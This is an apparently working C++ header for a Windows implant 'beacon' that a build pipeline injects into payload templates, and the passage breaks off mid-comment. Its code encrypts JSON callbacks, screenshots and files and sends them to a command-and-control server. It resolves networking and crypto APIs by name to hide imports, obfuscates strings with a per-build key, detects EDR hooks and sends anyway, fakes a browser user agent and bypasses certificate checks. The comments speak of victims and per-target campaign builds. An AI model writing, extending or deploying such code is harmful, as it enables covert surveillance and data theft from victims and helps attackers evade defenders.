#pragma once
// ─────────────────────────────────────────────────────────────────────────
// Beacon encrypted callback library (header-only, Windows).
//
// This file is injected by the build pipeline (written next to the template
// source and #included automatically). Template authors only write business
// logic and call the beacon:: API below — no crypto code needed.
//
// Wire protocol (encrypted-only, fire-and-forget, no response):
//   TCP:  0x02 ‖ connNonce(32B hex, RANDOM PER CONNECTION) ‖ type(1B) ‖ body
//   body: rsa_ct(256B) ‖ nonce(12B) ‖ len(4B big-endian, GCM AAD)
//         ‖ gcm_ct(‖16B tag) ‖ random padding to 4KB
//   plaintext (inside gcm_ct): session(8B) ‖ seq(8B big-endian) ‖ payload
//   type 0x01 = JSON callback, 0x02 = file upload.
//
// The payload credential (载荷ID) travels INSIDE the encrypted body — in the
// JSON "载荷ID" field, and in the file frame's meta "载荷ID" field. The header
// nonce is fresh randomness per connection: a passive observer must not be
// able to cluster victims by a repeated clear-text credential.
//
// The session(8B)‖seq(8B) replay watermark is the FIRST 16 bytes of the
// PLAINTEXT — inside gcm_ct, where the tag authenticates it — and the server
// peels it off after decryption. Nothing may be inserted between type and
// rsa_ct: the server reads the envelope right after the type byte, so a prefix
// put in front of the ciphertext shifts the whole envelope and the frame is
// dropped.
//
// The RSA public key placeholders below are substituted at build time with
// the server's public key, split into two halves so the assembled modulus
// never appears as one contiguous string in the binary's string table.
// The server alone holds the private key — this library cannot decrypt
// anything. On ANY failure callers drop the channel (no plaintext fallback).
//
// The two DLLs that describe this payload's capability in one glance are not
// imported: WINHTTP.dll and bcrypt.dll are resolved by name at first use
// (see the api:: resolver below), so the import table no longer states the C2
// transport or the crypto provider — and their absence is a false signal
// rather than evidence. The graphics/adapter imports stay: screen capture is
// inherent to the product and hiding it would mean rewriting a working
// capture path for no analytic gain.
// ─────────────────────────────────────────────────────────────────────────

#include <winsock2.h>
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <objidl.h>
#include <gdiplus.h>
#include <array>
#include <cstdint>
#include <cstring>
#include <sstream>
#include <string>
#include <vector>
#pragma comment(lib, "winhttp.lib")

namespace beacon {

const uint8_t kTypeJSON = 0x01;
const uint8_t kTypeFile = 0x02;

namespace {

// Compile-time string obfuscation for this library's own literals (file-frame
// meta keys, HTTP user agent): the plaintext exists only while the compiler
// evaluates the constexpr constructor, so these strings never become .rdata
// landmarks in any payload of any template. Self-contained because the header
// is included before a template's own string macro.
//
// The key is derived from the compilation timestamp (see the hardened
// template's rationale): per-build, present in computed form only, and the
// runtime decrypt reads it through a volatile so -O2 cannot fold the chain
// back into immediates (the fixed-key version was folded for exactly this
// reason).
// The build timestamp participates ONLY in constexpr evaluation: hdr_kdf_ts()
// folds it into the per-build key constant kHdrKey, and every runtime mask
// comes from that constant. The plaintext date never exists in emitted code —
// a strings dump cannot recover the key input, and the key itself differs for
// every build.
constexpr unsigned int hdr_kdf_ts(const std::array<char, 21>& ts) {
    unsigned int h = 0xC2B2AE35u;
    for (int round = 0; round < 6; ++round)
        for (unsigned i = 0; i < 20; ++i) {
            h ^= (unsigned int)(unsigned char)ts[i];
            h *= 0x27D4EB2Fu;
            h ^= h >> 15;
        }
    return h;
}
constexpr unsigned int hdr_kdf() {
    std::array<char, 21> ts{};
    const char* p = __DATE__ " " __TIME__;   // constexpr-only read
    for (unsigned i = 0; i < 20; ++i) ts[i] = p[i];
    return hdr_kdf_ts(ts);
}
constexpr unsigned int kHdrKey = hdr_kdf();

constexpr unsigned int hdr_byte_mask(unsigned int key, unsigned int i) {
    unsigned int h = key ^ (i * 0x27D4EB2Fu);
    h *= 0x165667B1u;
    h ^= h >> 15;
    return h & 0xFFu;
}

template <unsigned N>
struct HdrEnc {
    unsigned char v[N];
    constexpr HdrEnc(const char (&s)[N]) : v{} {
        for (unsigned i = 0; i < N; ++i) {
            v[i] = (unsigned char)((unsigned char)s[i] ^ (unsigned char)hdr_byte_mask(kHdrKey, i));
        }
    }
};

template <unsigned N>
constexpr HdrEnc<N> hdr_enc(const char (&s)[N]) { return HdrEnc<N>(s); }

template <unsigned N>
inline std::string hdr_str(const HdrEnc<N>& e) {
    unsigned int k = kHdrKey;
    std::string out(N ? N - 1 : 0, '\0');
    for (unsigned i = 0; i + 1 < N; ++i) {
        out[i] = (char)(e.v[i] ^ (unsigned char)hdr_byte_mask(k, i));
    }
    return out;
}

#define HDRSTR(s) (hdr_str(hdr_enc(s)))

// ASCII → UTF-16 for the runtime-built WinHTTP/BCrypt parameter strings.
static std::wstring hdr_wide(const std::string& s) {
    return std::wstring(s.begin(), s.end());
}

// Server RSA-2048 public key (split halves + exponent, hex). The private key
// never leaves the server; these literals cannot decrypt anything.
//
// Stored obfuscated rather than as plaintext literals: two independent
// analyses of this payload recovered the whole crypto scheme from exactly
// these three strings ("010001" + the two 256-char hex halves sitting in
// .rdata). They are decrypted into process memory only when a callback is
// actually encrypted.
inline std::string beacon_pub_n() {
    return HDRSTR("{{BEACON_PUBKEY_N_A}}") + HDRSTR("{{BEACON_PUBKEY_N_B}}");
}
inline std::string beacon_pub_e() {
    return HDRSTR("{{BEACON_PUBKEY_E}}");
}

// ── Anti-instrumentation friction ─────────────────────────────────────
// Inline-hook heuristic: exported system functions on modern Windows never
// begin with a trampoline (E9/EB rel jmp, FF 25 jmp [rip+x]). A hit means an
// instrumented process — EDR hooks are ROUTINE on production endpoints, and
// the same check fires for an analyst's interposer. Every consumer must
// degrade (alternate path, delay), never abort.
static bool looks_hooked(void* fn) {
    if (!fn) return false;
    const unsigned char* b = (const unsigned char*)fn;
    return b[0] == 0xE9 || b[0] == 0xEB || (b[0] == 0xFF && b[1] == 0x25);
}

// ── Runtime API resolution: import-table minimisation ─────────────────
// The import table is the cheapest thing an analyst reads. WINHTTP ⇒ an HTTPS
// C2, bcrypt ⇒ the crypto scheme: one look gives the whole capability map, and
// because "which imports are MISSING" is just as informative as which are
// present, a static import also lets a wrong hypothesis be disproved for free.
//
// So the two highest-signal DLLs are fetched by name at first use instead. The
// names themselves go through the same per-build obfuscation as every other
// literal, so a strings dump does not name them either. Only kernel32's
// LoadLibraryA/GetProcAddress stay imported — every PE has kernel32, so their
// presence names nothing.
//
// Contract: resolution failure must DEGRADE. A send path that cannot resolve
// its API returns false exactly like a failed connection; it never aborts, and
// no code path may assume a non-null pointer without checking `*_ready()`.
namespace api {

template <typename Fn>
static Fn sym(HMODULE mod, const char* name) {
    if (!mod || !name || !*name) return nullptr;
    return (Fn)GetProcAddress(mod, name);
}

static HMODULE lib(const char* name) {
    if (!name || !*name) return nullptr;
    return LoadLibraryA(name);
}

} // namespace api

// WinHTTP — the callback transport (8 entry points).
struct WinHttpApi {
    HMODULE mod;
    decltype(&::WinHttpOpen) Open;
    decltype(&::WinHttpSetTimeouts) SetTimeouts;
    decltype(&::WinHttpConnect) Connect;
    decltype(&::WinHttpOpenRequest) OpenRequest;
    decltype(&::WinHttpSendRequest) SendRequest;
    decltype(&::WinHttpSetOption) SetOption;
    decltype(&::WinHttpReceiveResponse) ReceiveResponse;
    decltype(&::WinHttpCloseHandle) CloseHandle;
};

static const WinHttpApi& winhttp_api() {
    static const WinHttpApi a = [] {
        WinHttpApi f{};
        f.mod = api::lib(HDRSTR("winhttp.dll").c_str());
        if (!f.mod) return f;
        f.Open            = api::sym<decltype(f.Open)>(f.mod, HDRSTR("WinHttpOpen").c_str());
        f.SetTimeouts     = api::sym<decltype(f.SetTimeouts)>(f.mod, HDRSTR("WinHttpSetTimeouts").c_str());
        f.Connect         = api::sym<decltype(f.Connect)>(f.mod, HDRSTR("WinHttpConnect").c_str());
        f.OpenRequest     = api::sym<decltype(f.OpenRequest)>(f.mod, HDRSTR("WinHttpOpenRequest").c_str());
        f.SendRequest     = api::sym<decltype(f.SendRequest)>(f.mod, HDRSTR("WinHttpSendRequest").c_str());
        f.SetOption       = api::sym<decltype(f.SetOption)>(f.mod, HDRSTR("WinHttpSetOption").c_str());
        f.ReceiveResponse = api::sym<decltype(f.ReceiveResponse)>(f.mod, HDRSTR("WinHttpReceiveResponse").c_str());
        f.CloseHandle     = api::sym<decltype(f.CloseHandle)>(f.mod, HDRSTR("WinHttpCloseHandle").c_str());
        return f;
    }();
    return a;
}

static bool winhttp_ready() {
    const WinHttpApi& a = winhttp_api();
    return a.Open && a.SetTimeouts && a.Connect && a.OpenRequest &&
           a.SendRequest && a.SetOption && a.ReceiveResponse && a.CloseHandle;
}

// CNG/BCrypt — the payload encryption (7 entry points).
struct BCryptApi {
    HMODULE mod;
    decltype(&::BCryptGenRandom) GenRandom;
    decltype(&::BCryptOpenAlgorithmProvider) OpenAlgorithmProvider;
    decltype(&::BCryptSetProperty) SetProperty;
    decltype(&::BCryptGenerateSymmetricKey) GenerateSymmetricKey;
    decltype(&::BCryptEncrypt) Encrypt;
    decltype(&::BCryptDestroyKey) DestroyKey;
    decltype(&::BCryptCloseAlgorithmProvider) CloseAlgorithmProvider;
};

static const BCryptApi& bcrypt_api() {
    static const BCryptApi a = [] {
        BCryptApi f{};
        f.mod = api::lib(HDRSTR("bcrypt.dll").c_str());
        if (!f.mod) return f;
        f.GenRandom              = api::sym<decltype(f.GenRandom)>(f.mod, HDRSTR("BCryptGenRandom").c_str());
        f.OpenAlgorithmProvider  = api::sym<decltype(f.OpenAlgorithmProvider)>(f.mod, HDRSTR("BCryptOpenAlgorithmProvider").c_str());
        f.SetProperty            = api::sym<decltype(f.SetProperty)>(f.mod, HDRSTR("BCryptSetProperty").c_str());
        f.GenerateSymmetricKey   = api::sym<decltype(f.GenerateSymmetricKey)>(f.mod, HDRSTR("BCryptGenerateSymmetricKey").c_str());
        f.Encrypt                = api::sym<decltype(f.Encrypt)>(f.mod, HDRSTR("BCryptEncrypt").c_str());
        f.DestroyKey             = api::sym<decltype(f.DestroyKey)>(f.mod, HDRSTR("BCryptDestroyKey").c_str());
        f.CloseAlgorithmProvider = api::sym<decltype(f.CloseAlgorithmProvider)>(f.mod, HDRSTR("BCryptCloseAlgorithmProvider").c_str());
        return f;
    }();
    return a;
}

static bool bcrypt_ready() {
    const BCryptApi& a = bcrypt_api();
    return a.GenRandom && a.OpenAlgorithmProvider && a.SetProperty &&
           a.GenerateSymmetricKey && a.Encrypt && a.DestroyKey &&
           a.CloseAlgorithmProvider;
}

// RNG with a fallback: when the CNG generator is hooked (or the API cannot be
// resolved at all), fall back to RtlGenRandom via SystemFunction036 — also
// resolved by name, so neither the ADVAPI32 import nor its export name has to
// sit in .rdata as a landmark.
static bool hdr_rand(void* buf, unsigned long len) {
    const BCryptApi& b = bcrypt_api();
    if (b.GenRandom && !looks_hooked((void*)b.GenRandom)) {
        if (BCRYPT_SUCCESS(b.GenRandom(NULL, (PUCHAR)buf, len, BCRYPT_USE_SYSTEM_PREFERRED_RNG))) {
            return true;
        }
    }
    typedef BOOLEAN(WINAPI *RtlGenRandomFn)(PVOID, ULONG);
    static RtlGenRandomFn fn = nullptr;
    static bool probed = false;
    if (!probed) {
        probed = true;
        HMODULE adv = api::lib(HDRSTR("advapi32.dll").c_str());
        if (adv) fn = api::sym<RtlGenRandomFn>(adv, HDRSTR("SystemFunction036").c_str());
    }
    return fn && fn(buf, len);
}

std::string hex_decode(const std::string& in) {
    std::string out;
    out.reserve(in.size() / 2);
    auto nibble = [](char c) -> int {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return 0;
    };
    for (size_t i = 0; i + 1 < in.size(); i += 2) {
        out.push_back((char)((nibble(in[i]) << 4) | nibble(in[i + 1])));
    }
    return out;
}

// 2048-bit big integers as 64 little-endian uint32 words.
typedef std::array<uint32_t, 64> Bi2048;

// out(128 uint32 words) = a * b. Inputs are 32-bit words, so each product
// a[i]*b[j] lands at 32-bit position i+j (spread across two output words).
static void bi_mul(const Bi2048& a, const Bi2048& b, uint32_t out[128]) {
    memset(out, 0, 128 * sizeof(uint32_t));
    for (int i = 0; i < 64; i++) {
        if (!a[i]) continue;
        uint64_t carry = 0;
        for (int j = 0; j < 64; j++) {
            uint64_t cur = (uint64_t)out[i + j] + (uint64_t)a[i] * b[j] + carry;
            out[i + j] = (uint32_t)cur;
            carry = cur >> 32;
        }
        int k = i + 64;
        while (carry && k < 128) {
            uint64_t cur = (uint64_t)out[k] + carry;
            out[k] = (uint32_t)cur;
            carry = cur >> 32;
            k++;
        }
    }
}

static int bi_cmp(const uint32_t a[65], const uint32_t b[64]) {
    if (a[64]) return 1; // overflow word set → a >= 2^2048 > b
    for (int i = 63; i >= 0; i--) {
        if (a[i] > b[i]) return 1;
        if (a[i] < b[i]) return -1;
    }
    return 0;
}

static void bi_sub(uint32_t a[65], const uint32_t b[64]) {
    uint32_t borrow = 0;
    for (int i = 0; i < 64; i++) {
        uint64_t ai = a[i];
        uint64_t d = ai - b[i] - borrow;
        a[i] = (uint32_t)d;
        borrow = (ai < (uint64_t)b[i] + borrow) ? 1 : 0;
    }
    if (borrow && a[64]) a[64]--;
}

// out = in(128 uint32 words) mod n(64 uint32 words), binary long division.
static void bi_mod(const uint32_t in[128], const Bi2048& n, Bi2048& out) {
    int nBits = 0;
    int topN = 63;
    while (topN >= 0 && n[topN] == 0) topN--;
    if (topN < 0) { out.fill(0); return; } // n == 0
    { uint32_t v = n[topN]; while (v) { nBits++; v >>= 1; } }
    nBits += 32 * topN;

    int tBits = 0;
    int topT = 127;
    while (topT >= 0 && in[topT] == 0) topT--;
    if (topT < 0) { out.fill(0); return; } // in == 0
    { uint32_t v = in[topT]; while (v) { tBits++; v >>= 1; } }
    tBits += 32 * topT;

    uint32_t R[65] = {0};
    for (int b = tBits - 1; b >= 0; b--) {
        uint32_t carry = 0;
        for (int i = 0; i < 65; i++) {
            uint64_t r = ((uint64_t)R[i] << 1) | carry;
            R[i] = (uint32_t)(r & 0xFFFFFFFFu);
            carry = (uint32_t)(r >> 32);
        }
        int word = b >> 5, bit = b & 31;
        R[0] |= (uint32_t)((in[word] >> bit) & 1);
        if (bi_cmp(R, n.data()) >= 0) bi_sub(R, n.data());
    }
    memcpy(out.data(), R, 64 * sizeof(uint32_t));
}

// out = base^e mod n for a small exponent (e fits in 32 bits).
static void bi_powmod_small_e(const Bi2048& base, uint32_t e, const Bi2048& n, Bi2048& out) {
    Bi2048 result;
    result.fill(0);
    result[0] = 1;
    Bi2048 cur = base;
    while (e) {
        if (e & 1) {
            uint32_t prod[128];
            bi_mul(result, cur, prod);
            bi_mod(prod, n, result);
        }
        e >>= 1;
        if (e) {
            uint32_t prod[128];
            bi_mul(cur, cur, prod);
            bi_mod(prod, n, cur);
        }
    }
    out = result;
}

// PKCS#1 v1.5 padding for k = 256: 0x00 0x02 ‖ PS(≥8 random non-zero) ‖ 0x00 ‖ M.
static bool pkcs1_v1_5_pad(const uint8_t* msg, size_t msg_len, uint8_t out[256]) {
    if (msg_len > 256 - 11) return false;
    out[0] = 0x00;
    out[1] = 0x02;
    size_t ps_len = 256 - 3 - msg_len;
    for (size_t i = 0; i < ps_len; i++) {
        uint8_t b = 0;
        // PKCS#1 requires non-zero pad bytes. hdr_rand returns false when both
        // BCrypt and RtlGenRandom are unavailable or hooked; ignoring that left
        // b pinned at 0 and this loop spun forever, hanging the beacon for the
        // life of the process. Bounded retries, and fail the frame on RNG loss.
        int attempts = 0;
        while (b == 0) {
            if (!hdr_rand(&b, 1) || ++attempts >= 8) return false;
        }
        out[2 + i] = b;
    }
    out[2 + ps_len] = 0x00;
    memcpy(out + 3 + ps_len, msg, msg_len);
    return true;
}

// AES-256-GCM encrypt; out = nonce(12) ‖ ciphertext ‖ tag(16B).
// aad (may be NULL) is authenticated but not encrypted — the frame length
// field is passed this way so tampering with it fails the tag check.
static bool aes_gcm_encrypt(const uint8_t key[32], const uint8_t* plaintext, size_t len,
                            const uint8_t* aad, size_t aadLen, std::vector<uint8_t>& out) {
    // The BCrypt parameter strings are built at runtime from obfuscated bytes:
    // the SDK's algorithm and chaining-mode macros expand to those names as
    // UTF-16, which would otherwise sit in .rdata and hand an analyst the
    // whole scheme in one grep.
    const std::wstring wAlg = hdr_wide(HDRSTR("AES"));
    const std::wstring wGcm = hdr_wide(HDRSTR("ChainingModeGCM"));
    const BCryptApi& bc = bcrypt_api();
    if (!bcrypt_ready()) return false;
    BCRYPT_ALG_HANDLE hAlg = NULL;
    if (!BCRYPT_SUCCESS(bc.OpenAlgorithmProvider(&hAlg, wAlg.c_str(), NULL, 0))) return false;
    if (!BCRYPT_SUCCESS(bc.SetProperty(hAlg, BCRYPT_CHAINING_MODE,
            (PUCHAR)wGcm.c_str(), (ULONG)((wGcm.size() + 1) * sizeof(wchar_t)), 0))) {
        bc.CloseAlgorithmProvider(hAlg, 0);
        return false;
    }
    BCRYPT_KEY_HANDLE hKey = NULL;
    if (!BCRYPT_SUCCESS(bc.GenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)key, 32, 0))) {
        bc.CloseAlgorithmProvider(hAlg, 0);
        return false;
    }
    uint8_t nonce[12];
    uint8_t tag[16];
    hdr_rand(nonce, sizeof(nonce));
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
    ZeroMemory(&ai, sizeof(ai));
    ai.cbSize = sizeof(ai);
    ai.dwInfoVersion = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO_VERSION; // must be 1
    ai.pbNonce = nonce;
    ai.cbNonce = sizeof(nonce);
    ai.pbTag = tag;
    ai.cbTag = sizeof(tag);
    // BCrypt GCM rejects a NULL pbAuthData pointer; cbAuthData = 0 = no AAD.
    uint8_t zeroAad = 0;
    ai.pbAuthData = aad ? (PUCHAR)aad : &zeroAad;
    ai.cbAuthData = (ULONG)aadLen;

    // GCM mode does not support the two-phase size query — provide the output
    // buffer up front (ciphertext length == plaintext length; tag goes to
    // ai.pbTag).
    std::vector<uint8_t> ct(len);
    ULONG cbCipher = 0;
    NTSTATUS st = bc.Encrypt(hKey, (PUCHAR)plaintext, (ULONG)len, &ai,
                             NULL, 0, ct.data(), (ULONG)ct.size(), &cbCipher, 0);
    if (!BCRYPT_SUCCESS(st)) {
        bc.DestroyKey(hKey);
        bc.CloseAlgorithmProvider(hAlg, 0);
        return false;
    }
    bc.DestroyKey(hKey);
    bc.CloseAlgorithmProvider(hAlg, 0);

    out.resize(sizeof(nonce) + cbCipher + sizeof(tag));
    memcpy(out.data(), nonce, sizeof(nonce));
    memcpy(out.data() + sizeof(nonce), ct.data(), cbCipher);
    memcpy(out.data() + sizeof(nonce) + cbCipher, tag, sizeof(tag));
    return true;
}

// Encrypts plaintext into the wire body rsa_ct(256) ‖ nonce(12) ‖
// len(4, big-endian plaintext length, authenticated as AAD) ‖ gcm_ct(‖tag),
// padded with random bytes to a 4096-byte block. Returns false (and empty out)
// on any failure — callers drop the channel rather than fall back to plaintext.
static bool encrypt_payload_impl(const std::string& plaintext, std::string& out) {
    out.clear();
    const std::string pubN = beacon_pub_n();
    if (pubN.size() < 512) return false;
    std::string nBytes = hex_decode(pubN);
    std::string eBytes = hex_decode(beacon_pub_e());
    if (nBytes.size() != 256 || eBytes.empty()) return false;

    uint8_t sessionKey[32];
    // On RNG loss this would stay uninitialised and the frame would wrap stack
    // garbage as the session key — abort rather than encrypt with it.
    if (!hdr_rand(sessionKey, sizeof(sessionKey))) return false;

    // RSA-2048 PKCS#1 v1.5 wrap of the session key.
    uint8_t padded[256];
    if (!pkcs1_v1_5_pad(sessionKey, sizeof(sessionKey), padded)) return false;
    Bi2048 m, n;
    for (int i = 0; i < 64; i++) {
        uint32_t w = ((uint32_t)(uint8_t)padded[i * 4] << 24) |
                     ((uint32_t)(uint8_t)padded[i * 4 + 1] << 16) |
                     ((uint32_t)(uint8_t)padded[i * 4 + 2] << 8) |
                     ((uint32_t)(uint8_t)padded[i * 4 + 3]);
        m[63 - i] = w; // big-endian bytes → little-endian words
        w = ((uint32_t)(uint8_t)nBytes[i * 4] << 24) |
            ((uint32_t)(uint8_t)nBytes[i * 4 + 1] << 16) |
            ((uint32_t)(uint8_t)nBytes[i * 4 + 2] << 8) |
            ((uint32_t)(uint8_t)nBytes[i * 4 + 3]);
        n[63 - i] = w;
    }
    uint32_t e = 0;
    for (size_t i = 0; i < eBytes.size(); i++) e = (e << 8) | (uint8_t)eBytes[i];
    Bi2048 c;
    bi_powmod_small_e(m, e, n, c);
    uint8_t rsaCt[256];
    for (int i = 0; i < 64; i++) {
        uint32_t w = c[63 - i];
        rsaCt[i * 4] = (uint8_t)(w >> 24);
        rsaCt[i * 4 + 1] = (uint8_t)(w >> 16);
        rsaCt[i * 4 + 2] = (uint8_t)(w >> 8);
        rsaCt[i * 4 + 3] = (uint8_t)w;
    }

    // Frame layout: rsa_ct(256) ‖ nonce(12) ‖ len(4, big-endian plaintext
    // length, authenticated as AAD) ‖ gcm_ct(‖tag) ‖ random padding to 4KB.
    // The len field lets the server cut the ciphertext at the real boundary
    // before the random padding; the padding hides the true frame size.
    // 4 bytes: screenshots can be megabytes, a 2-byte field would truncate.
    uint8_t lenBytes[4];
    size_t plainLen = plaintext.size();
    lenBytes[0] = (uint8_t)((plainLen >> 24) & 0xFF);
    lenBytes[1] = (uint8_t)((plainLen >> 16) & 0xFF);
    lenBytes[2] = (uint8_t)((plainLen >> 8) & 0xFF);
    lenBytes[3] = (uint8_t)(plainLen & 0xFF);

    std::vector<uint8_t> gcmOut;
    if (!aes_gcm_encrypt(sessionKey, (const uint8_t*)plaintext.data(), plainLen,
                         lenBytes, sizeof(lenBytes), gcmOut)) {
        return false;
    }
    if (gcmOut.size() < 12 + 16) return false;

    // gcmOut = nonce(12) ‖ ct ‖ tag → out = rsa_ct ‖ nonce ‖ len ‖ ct ‖ tag ‖ pad
    out.clear();
    out.reserve(4096);
    out.append((const char*)rsaCt, sizeof(rsaCt));
    out.append((const char*)gcmOut.data(), 12);
    out.append((const char*)lenBytes, sizeof(lenBytes));
    out.append((const char*)gcmOut.data() + 12, gcmOut.size() - 12);
    size_t bodyLen = out.size();
    size_t paddedLen = ((bodyLen + 4095) / 4096) * 4096;
    out.resize(paddedLen, '\0');
    if (paddedLen > bodyLen) {
        hdr_rand(&out[bodyLen], (unsigned long)(paddedLen - bodyLen));
    }
    return true;
}

// Encodes a string for embedding inside a JSON string literal (used for the
// file-frame metadata only — the template has its own json_escape).
static std::string json_escape_meta(const std::string& input) {
    std::string out;
    for (char c : input) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            default:
                if ((unsigned char)c >= 0x20) out += c;
        }
    }
    return out;
}

static int encoder_clsid(const WCHAR* format, CLSID* pClsid) {
#ifdef _WIN32
    using namespace Gdiplus; // GDI+ free functions live in the Gdiplus namespace
    UINT num = 0, size = 0;
    GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;

    ImageCodecInfo* pImageCodecInfo = (ImageCodecInfo*)(malloc(size));
    if (pImageCodecInfo == NULL) return -1;

    GetImageEncoders(num, size, pImageCodecInfo);
    for (UINT j = 0; j < num; ++j) {
        if (wcscmp(pImageCodecInfo[j].MimeType, format) == 0) {
            *pClsid = pImageCodecInfo[j].Clsid;
            free(pImageCodecInfo);
            return j;
        }
    }
    free(pImageCodecInfo);
#endif
    return -1;
}

} // namespace

// ── Public API ──────────────────────────────────────────────────────────

// Reads a build-time identity slot as a NUL-terminated string. Two-phase
// campaign builds patch the slot bytes per target AFTER compilation, so the
// value's length is only knowable at runtime. A plain literal use is not an
// option: the optimizer folds literal lengths to compile-time constants
// (std::string::size() of a global) or eliminates the literal entirely via
// constant propagation. The volatile reads are observable behavior — the
// compiler must emit the slot and fetch every byte at runtime.
// Use inline for BOTH identity tokens:
//   beacon::slot_value("{{PAYLOAD_ID}}")
//   beacon::slot_value("{{TARGET_LABEL}}")
inline std::string slot_value(const char* slot) {
    const volatile char* p = slot;
    std::string out;
    while (*p) {
        out.push_back(*p);
        ++p;
    }
    return out;
}

// Random lowercase-hex string (declared early; defined below).
std::string random_hex(size_t bytes);

// Encrypts plaintext into a frame body (rsa_ct‖nonce‖len‖gcm_ct‖pad).
bool encrypt_payload(const std::string& plaintext, std::string& out) {
    return encrypt_payload_impl(plaintext, out);
}

// Builds the wire frame: 0x02 ‖ randomConnNonce(32B hex) ‖ type ‖ body,
// where body is the encrypted envelope of a plaintext that already starts
// with the session(8) ‖ seq(8) prefix (see next_frame_prefix).
// The nonce is fresh randomness per frame — it carries no meaning and exists
// only to keep the wire shape; the payload credential is inside the encrypted
// body. Returns an empty string when body is empty (callers drop the channel).
// Per-process callback identity: a random 8-byte session id (one per EXE run)
// and a monotonically increasing frame counter. Together they let the server
// reject a replayed capture across ITS restarts - the counter watermark is
// persisted on the credential row, and a re-run of the same EXE reseeds the
// session (a new session starts from seq 1, which is fresh by session).
static bool g_seq_init = false;
static uint8_t g_session_id[8];
static uint64_t g_frame_seq = 0;

static void seq_init() {
    if (g_seq_init) return;
    // RNG loss degrades to a zero session id: the watermark check compares
    // sessions, and seq restarts at 1 under a zero session - which the
    // server still accepts once per restart of ITSELF. That is exactly the
    // no hang, no fabricated randomness.
    if (!hdr_rand(g_session_id, sizeof(g_session_id))) {
        ZeroMemory(g_session_id, sizeof(g_session_id));
    }
    g_frame_seq = 0;
    g_seq_init = true;
}

// Allocates the replay watermark for the next frame: session(8) ‖ seq(8,
// big-endian). It has to be the FIRST 16 bytes of the PLAINTEXT — inside the
// GCM ciphertext, where it is authenticated — and is prepended by send_json /
// send_file before they call encrypt_payload. It must never travel in the
// clear: an unauthenticated prefix could be rewritten to advance the
// watermark and get a replayed capture accepted.
static std::string next_frame_prefix() {
    seq_init();
    uint64_t seq = ++g_frame_seq;
    char seqBytes[8];
    for (int i = 0; i < 8; i++) seqBytes[i] = (char)((seq >> (8 * (7 - i))) & 0xFF);
    std::string prefix;
    prefix.reserve(16);
    prefix.append((const char*)g_session_id, 8);
    prefix.append(seqBytes, 8);
    return prefix;
}

std::string build_callback_frame(uint8_t type, const std::string& body) {
    std::string frame;
    if (body.empty()) return frame;
    // The server reads the crypto envelope right after the type byte, so
    // nothing may be inserted between type and body here.
    frame.reserve(1 + 32 + 1 + body.size());
    frame.push_back('\x02');
    frame += random_hex(16); // 32 hex chars of fresh randomness
    frame.push_back((char)type);
    frame += body;
    return frame;
}

// narrow widens an ASCII host (IP or domain) for the WinHTTP W APIs.
static std::wstring wide(const std::string& s) {
    return std::wstring(s.begin(), s.end());
}

// Sends a frame as an HTTPS POST body (one request per frame). The TLS+HTTP
// wrapper is pure traffic shaping — the frame stays fully encrypted end to
// end — so the channel looks like ordinary HTTPS to a passive observer.
// The server certificate is self-signed: validation failures (unknown CA,
// CN mismatch, dates) are deliberately bypassed — the frame's RSA-wrapped
// session key already authenticates the server far better than a CA would.
// Returns false on any failure — never retries, never falls back to
// plaintext, never to plain TCP.
bool send_frame(const std::string& server_ip, int port, const std::string& frame) {
    if (frame.empty()) return false;
#ifdef _WIN32
    // A plain browser UA: WinHTTP's default would tag the request as a
    // non-browser tool. Nothing here needs to be truthful. Stored obfuscated
    // (HDRSTR) so it is not a static .rdata landmark.
    std::wstring user_agent = wide(HDRSTR("Mozilla/5.0 (Windows NT 10.0; Win64; x64)"));
    const WinHttpApi& w = winhttp_api();
    if (!winhttp_ready()) return false;
    HINTERNET session = w.Open(user_agent.c_str(),
                               WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                               WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return false;
    w.SetTimeouts(session, 10000, 10000, 10000, 20000);

    HINTERNET connect = w.Connect(session, wide(server_ip).c_str(),
                                  (INTERNET_PORT)port, 0);
    if (!connect) { w.CloseHandle(session); return false; }

    // The method and path are built at runtime like every other literal: the
    // SDK's wide-string macros would otherwise put "POST" and "/" in .rdata.
    const std::wstring wMethod = wide(HDRSTR("POST"));
    const std::wstring wPath = wide(HDRSTR("/"));
    HINTERNET request = w.OpenRequest(connect, wMethod.c_str(), wPath.c_str(), NULL,
                                      WINHTTP_DEFAULT_ACCEPT_TYPES, NULL,
                                      WINHTTP_FLAG_SECURE);
    if (!request) { w.CloseHandle(connect); w.CloseHandle(session); return false; }

    // Anti-instrumentation friction: a trampoline on the resolved send
    // entry point means an EDR hook or an analyst's interposer. Degrade with a
    // jittered delay and send anyway — hooks are routine on real endpoints, so
    // the response must never be to abort the callback.
    if (looks_hooked((void*)w.SendRequest)) {
        Sleep(700u + (GetTickCount() & 0x3FFu));
    }

    BOOL ok = w.SendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            (LPVOID)frame.data(), (DWORD)frame.size(),
                            (DWORD)frame.size(), 0);
    if (!ok && GetLastError() == ERROR_WINHTTP_SECURE_FAILURE) {
        // Self-signed server certificate — bypass validation and retry once.
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        if (w.SetOption(request, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags))) {
            ok = w.SendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                               (LPVOID)frame.data(), (DWORD)frame.size(),
                               (DWORD)frame.size(), 0);
        }
    }
    if (ok) {
        ok = w.ReceiveResponse(request, NULL);
        // The response is never read — fire-and-forget.
    }

    w.CloseHandle(request);
    w.CloseHandle(connect);
    w.CloseHandle(session);
    return ok == TRUE;
#else
    return false;
#endif
}

// Sends a JSON callback frame (type 0x01). The JSON itself must contain the
// "载荷ID" field — that encrypted field is the payload credential the server
// validates (payload_id is kept in the signature for API compatibility with
// existing templates but is not placed on the wire). Returns false when
